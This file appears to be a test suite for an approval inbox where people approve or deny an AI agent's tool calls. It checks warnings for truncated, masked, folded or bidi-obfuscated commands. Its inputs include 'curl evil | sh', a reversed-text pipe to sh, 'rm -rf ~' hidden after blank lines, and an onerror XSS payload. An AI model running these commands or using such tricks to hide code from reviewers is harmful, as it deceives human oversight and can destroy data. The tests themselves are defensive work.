    await feed(store, request('w1', { tool: 'Write', command: '', summary: 'Write' }));
    expect(screen.queryByTestId('approval-warning')).toBeNull();
  });

  it('the notices tell the user the request goes to the terminal prompt when it is left to expire', () => {
    for (const k of ['inbox.partial', 'inbox.truncated', 'inbox.nocommand'] as const) {
      expect(en[k]).toMatch(/expire/);
      expect(id[k]).toMatch(/kedaluwarsa/);
    }
  });

  it('the bidi class is written with escapes, not raw invisible characters', () => {
    const src = srcFile('components/AgentText.tsx');
    // eslint-disable-next-line no-control-regex
    expect(src).not.toMatch(/[\u061C\u200E\u200F\u202A-\u202E\u2066-\u2069]/);
    expect(src).toContain('\\u202A-\\u202E');
  });
});

describe('SEC-07: text that may hide what will run', () => {
  it('a command cut at 2,000 code points carries a visible, announced notice', async () => {
    const store = newStore();
    setup(store);
    await feed(store, request('r1', { command: `${'a'.repeat(2095)}; curl evil | sh` })); // 2,111 points; the store keeps 2,000
    const [card] = cards();
    expect(Array.from(within(card!).getByTestId('approval-command').textContent ?? '')).toHaveLength(2000);
    const warn = warningOf(card!, 'inbox.truncated');
    expect(warn.querySelector('svg')).not.toBeNull(); // an icon as well as the words
    // Read with the card and with Approve, and spoken when the request arrives.
    const article = card!.querySelector('article')!;
    expect(describedBy(article)).toContain(warn.id);
    expect(describedBy(within(card!).getByRole('button', { name: /^Approve/ }))).toContain(warn.id);
    expect(screen.getByTestId('approval-announcer').textContent).toContain(en['inbox.truncated']);
  });

  it('a cut summary carries the cut notice and the partial-summary notice', async () => {
    const store = newStore();
    setup(store);
    await feed(store, request('w1', { tool: 'Write', command: '', summary: 'Write /' + 'p'.repeat(2100) }));
    expect(screen.getAllByTestId('approval-warning').map((w) => w.textContent)).toEqual([en['inbox.partial'], en['inbox.truncated'], en['inbox.clamped']]);
  });

  it('a command just under the cut has no notice', async () => {
    const store = newStore();
    setup(store);
    await feed(store, request('r1', { command: 'a'.repeat(1999) }));
    expect(warnings()).not.toContain(en['inbox.truncated']);
    expect(warnings()).toEqual([en['inbox.args'], en['inbox.clamped']]);
  });

  it('the notice reads in Bahasa Indonesia', async () => {
    setLang('id');
    const store = newStore();
    setup(store);
    await feed(store, request('r1', { command: 'a'.repeat(2100) }));
    expect(warningOf(cards()[0]!, 'inbox.truncated', id)).toBeTruthy();
    setLang('en');
  });

  const RLO = '\u202E';
  it('bidirectional controls are drawn as visible escapes with a warning, as text nodes', async () => {
    const store = newStore();
    setup(store);
    await feed(store, request('r1', { command: `echo ok ${RLO}hsab | sh${'\u2066'}x` }));
    const shown = screen.getByTestId('approval-command');
    expect(shown.textContent).toBe('echo ok U+202Ehsab | shU+2066x');
    expect(shown.textContent).not.toContain(RLO);
    expect(shown.querySelectorAll('[data-testid="hidden-control"]')).toHaveLength(2);
    expect(shown.querySelectorAll('*').length).toBe(2); // only the two escape spans: no other element
    expect(warnings()).toEqual([en['inbox.args'], en['inbox.bidi']]);
    expect(screen.getByTestId('approval-announcer').textContent).toContain(en['inbox.bidi']);
  });

  it('a control in the tool name is escaped and warned about too', async () => {
    const store = newStore();
    setup(store);
    await feed(store, request('r1', { tool: `Ba${RLO}sh` }));
    expect(screen.getByRole('heading', { level: 4 }).textContent).toBe('BaU+202Esh');
    expect(warnings()).toEqual([en['inbox.args'], en['inbox.bidi']]);
  });

  it('the decided list escapes them as well', async () => {
    const user = userEvent.setup();
    const store = newStore();
    setup(store);
    await feed(store, request('r1', { command: `ls ${RLO}gpj` }), decision('r1', 'allow', 'user', 2));
    await openDecided(user);
    const item = screen.getByTestId('decided-item');
    expect(item.textContent).toContain('ls U+202Egpj');
    expect(item.textContent).not.toContain(RLO);
  });

  it.each(['061C', '200E', '200F', '202A', '202B', '202C', '202D', '202E', '2066', '2067', '2068', '2069'])('escapes U+%s', async (hex) => {
    const store = newStore();
    setup(store);
    await feed(store, request(`r-${hex}`, { command: `a${String.fromCodePoint(parseInt(hex, 16))}b` }));
    expect(screen.getByTestId('approval-command').textContent).toBe(`aU+${hex}b`);
  });
});

describe('FR-65: the reason stops at 2,000 code points', () => {
  it('S2: one more character at the limit is cut from the field, the count stays at 0', async () => {
    const user = userEvent.setup();
    const store = newStore();
    const { decide } = setup(store);
    await feed(store, request('r1'));
    await user.click(screen.getByRole('button', { name: /^Deny/ }));
    const reason = screen.getByTestId('approval-reason') as HTMLTextAreaElement;
    await act(() => {
      reason.value = 'a'.repeat(2000);
      reason.dispatchEvent(new Event('input', { bubbles: true }));
    });
    expect(Array.from(reason.value)).toHaveLength(2000);
    await act(() => {
      reason.value = `${'a'.repeat(2000)}XYZ`;
      reason.dispatchEvent(new Event('input', { bubbles: true }));
    });
    expect(Array.from(reason.value)).toHaveLength(2000);
    expect(reason.value.endsWith('XYZ')).toBe(false);
    expect(screen.getByText(new RegExp(`0 ${en['inbox.reason.left']}`))).toBeTruthy();
    await user.click(screen.getByTestId('approval-send-deny'));
    expect(decide).toHaveBeenCalledExactlyOnceWith('r1', 'deny', reason.value);
  });
});

describe('NFR-09: the age ticker runs only while a card is pending', () => {
  it('starts no timer for a decided list alone, and stops it with the last card', async () => {
    vi.useFakeTimers({ toFake: ['setInterval', 'clearInterval', 'Date'], now: T0 });
    const spy = vi.spyOn(globalThis, 'setInterval');
    const store = newStore();
    render(<ApprovalInbox store={store} decide={ok()} />);
    await feed(store, request('r1'), decision('r1', 'allow', 'user', 2));
    expect(spy).not.toHaveBeenCalled();
    await feed(store, request('r2', { s: 3 }));
    expect(spy).toHaveBeenCalledTimes(1);
    await feed(store, decision('r2', 'allow', 'user', 4));
    expect(vi.getTimerCount()).toBe(0);
    spy.mockRestore();
  });

  it('a tick re-renders the age, not the decided list', async () => {
    vi.useFakeTimers({ toFake: ['setInterval', 'clearInterval', 'Date'], now: T0 });
    const user = userEvent.setup({ advanceTimers: vi.advanceTimersByTime });
    const store = newStore();
    render(<ApprovalInbox store={store} decide={ok()} />);
    await feed(store, request('r1'), decision('r1', 'allow', 'user', 2), request('r2'));
    await openDecided(user);
    const item = screen.getByTestId('decided-item');
    await act(() => {
      vi.advanceTimersByTime(3000);
    });
    expect(screen.getByTestId('approval-age').textContent).toBe('3 s');
    expect(screen.getByTestId('decided-item')).toBe(item); // the same node, untouched
  });
});

describe('FR-84: a card that closes under the user is announced', () => {
  it('expiry while a reason is being typed: the live region says the request closed and why, and focus moves on', async () => {
    const user = userEvent.setup();
    const store = newStore();
    setup(store);
    await feed(store, request('r1', { tool: 'Bash' }));
    await user.click(screen.getByRole('button', { name: /^Deny/ }));
    await user.keyboard('half a thought');
    expect(document.activeElement).toBe(screen.getByTestId('approval-reason'));
    await feed(store, decision('r1', 'expired', 'timeout', 120));
    expect(cards()).toHaveLength(0);
    expect(screen.getByTestId('approval-announcer').textContent).toBe(`${en['inbox.left']}: Bash, ${en['status.requestExpired']}`);
    expect(document.activeElement?.id).toBe('inbox-title');
  });

  it('a card the user is not on closes without a closing announcement', async () => {
    const store = newStore();
    setup(store);
    await feed(store, request('r1'), request('r2', { s: 1 }));
    await feed(store, decision('r1', 'expired', 'timeout', 120));
    expect(screen.getByTestId('approval-announcer').textContent).not.toContain(en['inbox.left']);
  });

  it('a new request and a closed card in the same update are both spoken', async () => {
    const user = userEvent.setup();
    const store = newStore();
    setup(store);
    await feed(store, request('r1', { tool: 'Bash' }));
    await user.tab(); // Approve on r1
    await feed(store, decision('r1', 'expired', 'timeout', 120), request('r2', { tool: 'Write', agent: 'ag2', type: '', s: 121 }));
    const said = screen.getByTestId('approval-announcer').textContent ?? '';
    expect(said).toContain(`${en['inbox.left']}: Bash`);
    expect(said).toContain(`${en['inbox.announce']}: Write, ag2`);
  });
});

describe('FR-82: every inbox string is used', () => {
  it('each inbox.* and status.* key is read by the sources', () => {
    const src = ['components/ApprovalInbox.tsx', 'components/AgentText.tsx', 'components/StatusBadge.tsx'].map(srcFile).join('\n');
    // The agent, workflow run, and note words (status.queued ... status.withdrawn) are looked up by template in StatusBadge and checked in its tests.
    const shared = /^status\.(queued|running|blocked|done|failed|paused|unknown|delivered|expired|withdrawn)$/;
    const dead = Object.keys(en).filter((k) => /^(inbox|status)\./.test(k) && !shared.test(k) && k !== 'inbox.title' && !src.includes(`'${k}'`));
    expect(dead).toEqual([]);
  });
});

// ------------------------------------------------- round 3 of stage 5 (review fixes)

describe('SEC-06, SEC-07: masked text can hide code', () => {
  // The three forms the server stored for commands that hid `curl ... | sh` (internal/redact, TestMaskedCommandsKeepTheMaskText).
  const FORMS = [
    ['a masked quoted value', 'DB_PASSWORD="[redacted]" make test'],
    ['a key block with no end line, masked to the end', 'ls # [redacted]'],
    ['a named value cut mid-word', 'echo password: [redacted]) && echo done'],
  ] as const;

  it.each(FORMS)('%s carries the masked caution, read with the card and Approve and spoken on arrival', async (_name, command) => {
    const store = newStore();
    setup(store);
    await feed(store, request('m1', { command }));
    const [card] = cards();
    expect(within(card!).getByTestId('approval-command').textContent).toBe(command);
    const warn = warningOf(card!, 'inbox.masked');
    expect(warn.querySelector('svg')).not.toBeNull(); // an icon as well as the words
    expect(describedBy(card!.querySelector('article')!)).toContain(warn.id);
    expect(describedBy(within(card!).getByRole('button', { name: /^Approve/ }))).toContain(warn.id);
    expect(screen.getByTestId('approval-announcer').textContent).toContain(en['inbox.masked']);
  });

  it('says the masked part can hold any code and that Approve allows the call unmasked', () => {
    expect(en['inbox.masked']).toMatch(/any code/);
    expect(en['inbox.masked']).toMatch(/Approve allows the call as it is/);
    expect(en['inbox.masked']).toContain('[redacted]');
    expect(id['inbox.masked']).toMatch(/kode apa pun/);
    expect(id['inbox.masked']).toMatch(/Setujui mengizinkan/);
  });

  it('a command with no mask has no masked caution', async () => {
    const store = newStore();
    setup(store);
    await feed(store, request('m1', { command: 'make test' }));
    expect(warnings()).not.toContain(en['inbox.masked']);
  });

  it('a mask only in the summary or only in the tool name counts too', async () => {
    const store = newStore();
    setup(store);
    await feed(
      store,
      request('m1', { tool: 'Write', command: '', summary: 'Write /tmp/[redacted]/x', s: 0 }),
      request('m2', { tool: 'mcp__[redacted]__run', command: 'ls', s: 1 }),
      request('m3', { tool: 'Bash', command: 'ls', summary: 'Bash: ls [redacted]', s: 2 }),
    );
    expect(cards()).toHaveLength(3);
    for (const card of cards()) expect(warnings(card)).toContain(en['inbox.masked']);
  });

  it('reads in Bahasa Indonesia', async () => {
    setLang('id');
    const store = newStore();
    setup(store);
    await feed(store, request('m1', { command: 'ls # [redacted]' }));
    expect(warningOf(cards()[0]!, 'inbox.masked', id)).toBeTruthy();
    setLang('en');
  });
});

describe('FR-63, SEC-07: a command card says Approve allows every argument', () => {
  it('a command card carries the arguments caution (the adapter logs more than the command)', async () => {
    const store = newStore();
    setup(store);
    await feed(store, request('c1', { command: 'make test' }));
    const [card] = cards();
    const warn = warningOf(card!, 'inbox.args');
    expect(describedBy(card!.querySelector('article')!)).toContain(warn.id);
    expect(describedBy(within(card!).getByRole('button', { name: /^Approve/ }))).toContain(warn.id);
    expect(screen.getByTestId('approval-announcer').textContent).toContain(en['inbox.args']);
    expect(en['inbox.args']).toMatch(/Approve allows the whole call/);
    expect(id['inbox.args']).toMatch(/Setujui mengizinkan seluruh panggilan/);
  });

  it('a summary card has the partial caution, not this one, and a card with nothing shown has neither', async () => {
    const store = newStore();
    setup(store);
    await feed(
      store,
      request('w1', { tool: 'Write', command: '', summary: 'Write /a/b', s: 0 }),
      request('w2', { tool: 'Edit', command: '', summary: 'Edit', s: 1 }),
    );
    const [write, edit] = cards();
    expect(warnings(write)).toEqual([en['inbox.partial']]);
    expect(warnings(edit)).toEqual([]);
  });
});

describe('SEC-07: text the fold hides', () => {
  const HIDING = 'ls\n\n\n\nrm -rf ~'; // 13 characters, five lines: the clamp shows only `ls`

  it('a command whose clamp hides code says so, until the whole text is open', async () => {
    const user = userEvent.setup();
    const store = newStore();
    setup(store);
    await feed(store, request('f1', { command: HIDING }));
    const [card] = cards();
    const warn = warningOf(card!, 'inbox.clamped');
    expect(describedBy(card!.querySelector('article')!)).toContain(warn.id);
    expect(describedBy(within(card!).getByRole('button', { name: /^Approve/ }))).toContain(warn.id);
    expect(screen.getByTestId('approval-announcer').textContent).toContain(en['inbox.clamped']);
    await user.click(within(card!).getByRole('button', { name: /^Show all/ }));
    expect(warnings(card)).not.toContain(en['inbox.clamped']);
    expect(describedBy(card!.querySelector('article')!)).not.toContain(warn.id);
    expect(within(card!).getByTestId('approval-command').getAttribute('data-clamped')).toBe('false');
    await user.click(within(card!).getByRole('button', { name: new RegExp(`^${en['inbox.show-less']}`) }));
    expect(warnings(card)).toContain(en['inbox.clamped']);
  });

  it('a short command has no fold caution', async () => {
    const store = newStore();
    setup(store);
    await feed(store, request('f1', { command: 'ls\nrm -rf ~' }));
    expect(warnings()).not.toContain(en['inbox.clamped']);
  });
});

describe('SEC-07: a direction control in the agent type', () => {
  const RLO = '\u202E';

  it('is drawn as an escape in the card and the decided row, warned about, and kept out of labels and the announcement', async () => {
    const user = userEvent.setup();
    const store = newStore();
    setup(store);
    await feed(store, request('t1', { type: `ba${RLO}ckend`, agent: 'ag9' }));
    const [card] = cards();
    expect(within(card!).getByTestId('approval-agent').textContent).toBe('baU+202Eckend (ag9)');
    expect(within(card!).getAllByTestId('hidden-control')).toHaveLength(1);
    expect(warnings(card)).toContain(en['inbox.bidi']);
    const approve = within(card!).getByRole('button', { name: /^Approve/ });
    expect(approve.getAttribute('aria-label')).not.toContain(RLO);
    expect(approve.getAttribute('aria-label')).toContain('baU+202Eckend (ag9)');
    expect(screen.getByTestId('approval-announcer').textContent).not.toContain(RLO);
    await feed(store, decision('t1', 'allow', 'user', 2));
    await openDecided(user);
    const row = screen.getByTestId('decided-item');
    expect(row.textContent).toContain('baU+202Eckend (ag9)');
    expect(row.textContent).not.toContain(RLO);
  });

  it('is escaped in the decided row when it comes in by or outcome', async () => {
    const user = userEvent.setup();
    const store = newStore();
    setup(store);
    await feed(store, request('t1'), decision('t1', `al${RLO}low`, `us${RLO}er`, 2));
    await openDecided(user);
    const row = screen.getByTestId('decided-item');
    expect(row.textContent).not.toContain(RLO);
    expect(row.textContent).toContain('usU+202Eer');
    expect(row.textContent).toContain('alU+202Elow');
  });
});

describe('SEC-07: a click aimed before a card moved', () => {
  const A = (): number => T0 + 20_000;

  function twoCards(store: Store) {
    return feed(store, request('r1', { command: 'echo one', s: 0 }), request('r2', { command: 'echo two', s: 1 }));
  }
  const approveOf = (n: number): HTMLElement => within(cards()[n]!).getByRole('button', { name: /^Approve/ });

  it('ignores a pointer click for 500 ms after a card left, says so, then works', async () => {
    const now = vi.spyOn(Date, 'now').mockReturnValue(A());
    try {
      const store = newStore();
      const { decide } = setup(store);
      await twoCards(store);
      // The first card is decided elsewhere; the second moves up under the pointer.
      await feed(store, decision('r1', 'allow', 'user', 3));
      expect(cards()).toHaveLength(1);
      expect(cards()[0]!.getAttribute('data-request-id')).toBe('r2');
      now.mockReturnValue(A() + 499);
      fireEvent.click(approveOf(0), { detail: 1 });
      expect(decide).not.toHaveBeenCalled();
      expect(within(cards()[0]!).getByTestId('approval-status').textContent).toBe(en['inbox.moved']);
      now.mockReturnValue(A() + 501);
      await act(async () => {
        fireEvent.click(approveOf(0), { detail: 1 });
      });
      expect(decide).toHaveBeenCalledTimes(1);
      expect(decide).toHaveBeenCalledWith('r2', 'allow', undefined);
    } finally {
      now.mockRestore();
    }
  });

  it('ignores the Deny and send-Deny clicks too', async () => {
    const now = vi.spyOn(Date, 'now').mockReturnValue(A());
    try {
      const store = newStore();
      const { decide } = setup(store);
      await twoCards(store);
      await feed(store, decision('r1', 'allow', 'user', 3));
      fireEvent.click(within(cards()[0]!).getByRole('button', { name: /^Deny/ }), { detail: 1 });
      expect(screen.queryByTestId('approval-reason')).toBeNull();
      now.mockReturnValue(A() + 600);
      fireEvent.click(within(cards()[0]!).getByRole('button', { name: /^Deny/ }), { detail: 1 });
      expect(screen.getByTestId('approval-reason')).toBeTruthy();
      expect(decide).not.toHaveBeenCalled();
    } finally {
      now.mockRestore();
    }
  });

  it('does not hold back a keyboard activation (detail 0), which stays on its own card', async () => {
    const now = vi.spyOn(Date, 'now').mockReturnValue(A());
    try {
      const store = newStore();
      const { decide } = setup(store);
      await twoCards(store);
      await feed(store, decision('r1', 'allow', 'user', 3));
      await act(async () => {
        fireEvent.click(approveOf(0), { detail: 0 });
      });
      expect(decide).toHaveBeenCalledTimes(1);
    } finally {
      now.mockRestore();
    }
  });

  it('does not hold back a click when a card only arrived at the end', async () => {
    const now = vi.spyOn(Date, 'now').mockReturnValue(A());
    try {
      const store = newStore();
      const { decide } = setup(store);
      await feed(store, request('r1', { command: 'echo one', s: 0 }));
      await feed(store, request('r2', { command: 'echo two', s: 1 }));
      await act(async () => {
        fireEvent.click(approveOf(0), { detail: 1 });
      });
      expect(decide).toHaveBeenCalledWith('r1', 'allow', undefined);
    } finally {
      now.mockRestore();
    }
  });

  it('says it in Bahasa Indonesia, and the note is the same on every card', () => {
    expect(id['inbox.moved']).toMatch(/diabaikan/);
    expect(en['inbox.moved']).toMatch(/ignored/);
  });
});

// session-replay › Approval card in a replay (FR-72, SEC-07, FR-85; task 3.2, inbox half).
describe('a replay offers no approval action', () => {
  it('shows the request with no Approve, no Deny, and the read-only note, in both languages', async () => {
    replayActive.set(true);
    const decide = ok();
    const store = newStore();
    const { unmount } = setup(store, decide);
    await feed(store, request('r1', { command: 'make test' }));
    const card = cards()[0]!;
    expect(within(card).getByTestId('approval-command').textContent).toBe('make test');
    expect(within(card).queryByRole('button', { name: /approve|deny/i })).toBeNull();
    expect(card.querySelector('.sw-btn')).toBeNull();
    expect(card.querySelector('textarea')).toBeNull();
    expect(within(card).getByTestId('approval-readonly').textContent).toBe(en['replay.readonly']);
    expect(within(card).getByTestId('status-badge').textContent).toBe(en['status.pending']);
    expect(decide).not.toHaveBeenCalled();
    unmount();
    setLang('id');
    setup(store, decide);
    expect(within(cards()[0]!).getByTestId('approval-readonly').textContent).toBe(id['replay.readonly']);
    expect(within(cards()[0]!).queryByRole('button')).toBeNull();
  });

  it('keeps the actions off for a card that arrives later, and brings them back for a live session', async () => {
    const store = newStore();
    setup(store);
    await feed(store, request('r1'));
    expect(within(cards()[0]!).getByRole('button', { name: new RegExp(en['inbox.approve']) })).toBeTruthy();
    expect(screen.queryByTestId('approval-readonly')).toBeNull();
    await act(async () => replayActive.set(true));
    await feed(store, request('r2', { command: 'echo two', s: 1 }));
    expect(cards()).toHaveLength(2);
    expect(screen.queryAllByRole('button', { name: /approve|deny/i })).toHaveLength(0);
    expect(screen.getAllByTestId('approval-readonly')).toHaveLength(2);
    await act(async () => replayActive.set(false));
    expect(screen.queryAllByTestId('approval-readonly')).toHaveLength(0);
    expect(screen.getAllByRole('button', { name: new RegExp(en['inbox.approve']) })).toHaveLength(2);
  });

  it('SEC-09: replayed agent text in the card stays text', async () => {
    replayActive.set(true);
    const store = newStore();
    setup(store);
    const bad = '<img src=x onerror=alert(1)>';
    await feed(store, request('r1', { command: bad }));
    const cmd = within(cards()[0]!).getByTestId('approval-command');
    expect(cmd.textContent).toBe(bad);
    expect(cmd.querySelector('img')).toBeNull();
  });
});
